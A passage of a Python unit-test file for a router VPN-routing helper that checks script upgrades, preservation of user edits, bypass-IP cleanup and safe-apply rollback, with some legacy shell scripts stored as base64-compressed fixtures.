        TUNNEL_AB8A = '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'
        BYPASS_AB8A = 'eNqNVW1vm0gQ/gy/Yrp2anCCF7v9cnKplN41VaXKFylVo5ObRGuzOCtj2OPFJA30t98sLIHk3BfZEuzsvD7zzDB4QVcioumtOYB395KlKXw5X4Dli4SvM9gLBpenCxuCOIGUhyjjPnw6XYDP92LN0wnafY6B+T5N+C7ec2D66gS4LzLIbjm8++f89OLi5uP5BYQizWDFw7gAK5VszZ2US5YwdGtPzE7RI8Q0l0CGp39+/vj3goAHRAS5JHAFL1/Cg2ncrPY3UbwJ45XnmsaapRy1HQIignEwtqF3P4X5HHjK1qaR8gycAK33Mkq9oZWvBTj/QnqLCUU8K+JkC7O3FEugUR6GUGLVPpCUjijdEDyyYgvO2Wg58a5GMDINY/jK84hM4iwmKjNr+BrPbBfxb4IVyqSEWlQgopucJX4niiWPMI+eTk8/y3sXUmayO4Wz/ukuYffEhgeQiYiyAMhRCuQEhjOoTGNkm4bqXY2GwmZYVz4HP8bcldTvUNggOESjMBk+1DbVpGkneQZLloCDwIwIBjCW4ESIfu1Od6gBmDThQF/pkPJXITWcP4mo+117Uz1HkaFAKhU29vPotV9ZOW0AgoRAi4YSfhzxhhjHQQfWVoFF0/uUrkOcCoo50mIzfi5iB2TYuf/LmBxr0BGsNvWtAgv7uI6jTEQ5V/gcyHw7GIxpRdpURQBL7aAhuJqOKVzN1bBF0FAcCR8iRE1ZcwgEcn4XIvBgCQnOa0jiPOMN8d1J/aMuZGwVctgxrL0H/hzQpKd/WMtup2MPiADWoLkGpJ4Teu3zgOVhVl67Xyftn7pUDbNhbAoceURoryYfz6oPlvCmGPuNtzjDx/Gx3agqAKyhQOrjeqqHTrxZnNmALoaWOJ7aT5Uwv54SBuiUKlMr+nvwcMPUQ4Xv34FeW8WmxO6WWEuJ3bNp/66jmkNtXBx3WetJRD6/sxQAJ1g4URb4sOEtuE8VNwW8qENiavpd96Eb5tq6JHiP7bzDbdpPWCUipYy5008NJUvX+eOKPnfS81CprYBr/eav9188pNguPDoqx1Uj+3DZiAbjstJcq4db6+vx7gk/XD7KOkG/nJaZGPmRRwmXIW5/TaWZ64JmR/3J6fxg8/qxn2wEtRLUzPDwUJaPMfWqeLxpl4VCbly2eOEX4zeS+3U6/c2ihu6nqSmSY1S1lrtPn14TNVY5xvd5CEES79CFkPTVjPTyOohHZ4qf5R+aIjfiRGT3MP2hn2bdYBVmZf4HfDZckw=='

        def put(path, text):
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
            path.chmod(0o755)

        route_sh = self.router / 'route.sh'
        tunnel_sh = self.router / 'tunnel-routes.sh'
        bypass_sh = self.root / 'hotplug' / 'iface' / '30-pc-bypass'
        put(route_sh, zlib.decompress(base64.b64decode(ROUTE_AB8A)).decode())
        t_old = zlib.decompress(base64.b64decode(TUNNEL_AB8A)).decode().replace("PRIMARY_EP=''", "PRIMARY_EP='wg0'")
        put(tunnel_sh, t_old)
        b_old = zlib.decompress(base64.b64decode(BYPASS_AB8A)).decode().replace('BYPASS_IPS=""', 'BYPASS_IPS="192.168.1.50"')
        put(bypass_sh, b_old)

        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.wg0': 'interface',
            'network.wg0.proto': 'wireguard',
            'network.wg0.dns': '198.51.100.1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'wg0',
        }))
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='10.0.2.15', nexthop='10.0.2.2', dns=['10.0.2.3'])
        (self.root / 'ip_route.txt').write_text('default via 10.0.2.2 dev eth1 metric 100\n')
        (self.bin / 'wg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin / 'wg').chmod(0o755)
        self.env['PING_OK'] = '198.51.100.1'

        # (1) Unmodified older shipped scripts MUST upgrade while preserving PRIMARY_EP / BYPASS_IPS.
        self.run_helper('set-mode', 'auto')
        self.assertIn('# pilot-script-ver:', route_sh.read_text())
        self.assertIn('# pilot-script-ver:', tunnel_sh.read_text())
        self.assertIn('# pilot-script-ver:', bypass_sh.read_text())
        self.assertIn("PRIMARY_EP='wg0'", tunnel_sh.read_text())
        self.assertIn('BYPASS_IPS="192.168.1.50"', bypass_sh.read_text())
        self.assertNotIn('custom_scripts=', self.run_helper('status').stdout)

        # (2) Manually modified script MUST NOT be overwritten and MUST be reported via status.
        put(route_sh, route_sh.read_text() + '# user manual edit\n')
        put(tunnel_sh, tunnel_sh.read_text() + '# user manual edit\n')
        put(bypass_sh, bypass_sh.read_text() + '# user manual edit\n')
        self.run_helper('set-mode', 'auto')
        self.assertIn('# user manual edit', route_sh.read_text())
        self.assertIn('# user manual edit', tunnel_sh.read_text())
        self.assertIn('# user manual edit', bypass_sh.read_text())
        st_out = self.run_helper('status').stdout
        self.assertIn('custom_scripts=', st_out)

        # (3) 30-pc-bypass must NOT swallow ip route replace table 200 errors.
        bypass_sh.unlink(missing_ok=True)
        (self.root / 'pilot-custom-scripts').unlink(missing_ok=True)
        self.run_helper('set-bypass', '192.168.1.50', 'on')
        self.env['IP_ROUTE_REPLACE_FAIL'] = 'table 200'
        bypass_env = dict(self.env, ACTION='ifup')
        res = subprocess.run(['/bin/sh', str(bypass_sh)], env=bypass_env, capture_output=True, text=True)
        self.env.pop('IP_ROUTE_REPLACE_FAIL', None)
        self.assertNotEqual(res.returncode, 0, '30-pc-bypass must fail non-zero when ip route replace table 200 fails')

    def test_upgrade_scripts_safe_apply_preserves_bypass_and_endpoints_and_rolls_back(self):
        def put(path, text):
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
            path.chmod(0o755)

        route_sh = self.router / 'route.sh'
        tunnel_sh = self.router / 'tunnel-routes.sh'
        bypass_sh = self.root / 'hotplug' / 'iface' / '30-pc-bypass'

        old_route = '#!/bin/sh\n# legacy custom route\nexit 0\n'
        old_tunnel = (
            "#!/bin/sh\n"
            "# legacy custom tunnel-routes\n"
            "PRIMARY_EP=192.0.2.10\n"
            "BACKUP_EP='198.51.100.20'\n"
            "exit 0\n"
        )
        old_bypass = (
            "#!/bin/sh\n"
            "# legacy custom bypass\n"
            'BYPASS_IPS="192.0.2.50 198.51.100.60 192.0.2.50 "\n'
            "exit 0\n"
        )
        put(route_sh, old_route)
        put(tunnel_sh, old_tunnel)
        put(bypass_sh, old_bypass)

        # UCI has awg0 endpoint (takes precedence) and no awg1 endpoint (falls back to tunnel-routes.sh).
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.lan': 'interface',
            'network.lan.ipaddr': '192.0.2.1/24',
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
            'network.awg0_peer': 'amneziawg_awg0',
            'network.awg0_peer.endpoint_host': '192.0.2.99',
            'network.awg0.dns': '198.51.100.1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'awg0',
        }))
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='192.0.2.2', nexthop='192.0.2.254', dns=['192.0.2.3'])
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.254 dev eth1 metric 100\n')
        (self.bin / 'awg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin / 'awg').chmod(0o755)
        self.env['PING_OK'] = '198.51.100.1'

        # Detection keeps custom scripts untouched and reports custom_scripts + custom_scripts_sig.
        self.run_helper('set-mode', 'auto')
        st1 = self.run_helper('status').stdout
        self.assertIn('custom_scripts=', st1)
        self.assertIn('custom_scripts_sig=', st1)
        self.assertEqual(route_sh.read_text(), old_route)

        # (1) Safe Apply upgrade + rollback restores exact *.pre-pilot copies and custom_scripts.
        self.run_helper('safe-arm', '90', 'scripts', stdin='Скрипты маршрутизации\n')
        up_res = self.run_helper('upgrade-scripts').stdout
        self.assertIn('custom_scripts=\n', up_res)
        self.assertIn('primary_ep=192.0.2.99\n', up_res)
        self.assertIn('backup_ep=198.51.100.20\n', up_res)
        self.assertIn('bypass_ips=192.0.2.50 198.51.100.60\n', up_res)

        self.assertEqual((self.router / 'route.sh.pre-pilot').read_text(), old_route)
        self.assertEqual((self.router / 'tunnel-routes.sh.pre-pilot').read_text(), old_tunnel)
        self.assertEqual((bypass_sh.parent / '30-pc-bypass.pre-pilot').read_text(), old_bypass)

        self.assertIn('# pilot-script-ver:', route_sh.read_text())
        self.assertIn("PRIMARY_EP='192.0.2.99'", tunnel_sh.read_text())
        self.assertIn("BACKUP_EP='198.51.100.20'", tunnel_sh.read_text())
        self.assertIn('BYPASS_IPS="192.0.2.50 198.51.100.60"\n', bypass_sh.read_text())
        self.assertNotIn('custom_scripts=', self.run_helper('health').stdout)

        # Rollback restores all three originals and removes *.pre-pilot.
        self.run_helper('safe-rollback')
        self.assertEqual(route_sh.read_text(), old_route)
        self.assertEqual(tunnel_sh.read_text(), old_tunnel)
        self.assertEqual(bypass_sh.read_text(), old_bypass)
        self.assertFalse((self.router / 'route.sh.pre-pilot').exists())
        self.assertFalse((self.router / 'tunnel-routes.sh.pre-pilot').exists())
        self.assertFalse((bypass_sh.parent / '30-pc-bypass.pre-pilot').exists())
        self.assertIn('custom_scripts=', self.run_helper('health').stdout)

        # (2) Without UCI endpoints, falls back to unquoted PRIMARY_EP and single-quoted BACKUP_EP;
        # BYPASS_IPS with single quotes, extra spaces, duplicates, and invalid tokens is cleaned and deduped.
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.lan': 'interface',
            'network.lan.ipaddr': '192.0.2.1/24',
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
            'dhcp.h1': 'host',
            'dhcp.h1.ip': '192.0.2.50',
            'dhcp.h1.mac': 'aa:bb:cc:dd:ee:01',
            'dhcp.h1.name': 'laptop',
            'dhcp.h2': 'host',
            'dhcp.h2.ip': '192.0.2.60',
            'dhcp.h2.mac': 'aa:bb:cc:dd:ee:02',
            'dhcp.h2.name': 'phone',
            'dhcp.h3': 'host',
            'dhcp.h3.ip': '192.0.2.51',
            'dhcp.h3.mac': 'aa:bb:cc:dd:ee:03',
            'dhcp.h3.name': 'tablet',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'awg0',
        }))
        put(bypass_sh, "#!/bin/sh\nBYPASS_IPS=' 192.0.2.50   bad-token 999.0.0.1 192.0.2.60  192.0.2.50 '\n")
        (self.root / 'ip-neigh').write_text(
            '192.0.2.50 lladdr aa:bb:cc:dd:ee:01 REACHABLE\n'
            '192.0.2.60 lladdr aa:bb:cc:dd:ee:02 REACHABLE\n'
            '192.0.2.51 lladdr aa:bb:cc:dd:ee:03 REACHABLE\n'
        )
        (self.router / 'device-names').write_text(
            'aa:bb:cc:dd:ee:01\tlaptop\n'
            'aa:bb:cc:dd:ee:02\tphone\n'
            'aa:bb:cc:dd:ee:03\ttablet\n'
        )
        self.run_helper('safe-arm', '90', 'scripts', stdin='Скрипты маршрутизации\n')
        up2 = self.run_helper('upgrade-scripts').stdout
        self.assertIn('primary_ep=192.0.2.10\n', up2)
        self.assertIn('backup_ep=198.51.100.20\n', up2)
        self.assertIn('bypass_ips=192.0.2.50 192.0.2.60\n', up2)
        self.assertIn("PRIMARY_EP='192.0.2.10'", tunnel_sh.read_text())
        self.assertIn("BACKUP_EP='198.51.100.20'", tunnel_sh.read_text())
        self.assertIn('BYPASS_IPS="192.0.2.50 192.0.2.60"\n', bypass_sh.read_text())

        # Devices output preserves bypass flag for those devices.
        dev_out = self.run_helper('devices').stdout
        self.assertIn('192.0.2.50|aa:bb:cc:dd:ee:01||1|0|1|laptop|', dev_out)
        self.assertIn('192.0.2.60|aa:bb:cc:dd:ee:02||1|0|1|phone|', dev_out)
        self.assertIn('192.0.2.51|aa:bb:cc:dd:ee:03||0|0|1|tablet|', dev_out)

        # Confirm moves 30-pc-bypass.pre-pilot out of hotplug.d into backups.
        self.run_helper('safe-confirm')
        self.assertFalse((bypass_sh.parent / '30-pc-bypass.pre-pilot').exists())
        self.assertTrue((self.root / 'backups' / '30-pc-bypass.pre-pilot').exists())
        self.assertNotIn('custom_scripts=', self.run_helper('status').stdout)

        # (3) Error during upgrade-scripts restores already-replaced files from *.pre-pilot.
        put(route_sh, old_route)
        put(bypass_sh, 'BYPASS_IPS=192.0.2.50\n')
        self.run_helper('set-mode', 'auto')
        self.assertIn('custom_scripts=', self.run_helper('status').stdout)
        bypass_sh.parent.chmod(0o555)
        try:
            err_res = self.run_helper('upgrade-scripts', ok=False)
            self.assertNotEqual(err_res.returncode, 0)
        finally:
            bypass_sh.parent.chmod(0o755)
        self.assertEqual(route_sh.read_text(), old_route)
        self.assertFalse((self.router / 'route.sh.pre-pilot').exists())
        self.assertIn(str(route_sh), self.run_helper('status').stdout)

    def test_versioned_script_normal_upgrade_resilient_ep_and_bypass(self):
        ROUTE_AB8A = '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